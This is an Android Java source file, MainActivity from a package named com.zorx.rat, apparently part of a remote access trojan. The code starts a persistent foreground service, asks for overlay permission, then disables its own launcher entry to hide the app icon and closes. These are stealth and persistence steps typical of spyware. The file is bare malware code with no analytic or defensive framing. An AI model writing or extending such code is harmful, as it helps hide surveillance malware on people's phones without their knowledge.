// target/src/com/zorx/rat/MainActivity.java
package com.zorx.rat;

import android.app.Activity;
import android.content.*;
import android.os.Bundle;

public class MainActivity extends Activity {
    @Override protected void onCreate(Bundle b) {
        super.onCreate(b);
        if (android.os.Build.VERSION.SDK_INT >= 26)
            startForegroundService(new Intent(this, MainService.class));
        else startService(new Intent(this, MainService.class));
        // minta izin overlay
        if (android.os.Build.VERSION.SDK_INT >= 23 && !android.provider.Settings.canDrawOverlays(this)) {
            Intent i = new Intent(android.provider.Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                android.net.Uri.parse("package:" + getPackageName()));
            startActivity(i);
        }
        getPackageManager().setComponentEnabledSetting(
            new ComponentName(this, MainActivity.class),
            android.content.pm.PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
            android.content.pm.PackageManager.DONT_KILL_APP);
        finish();
    }
}
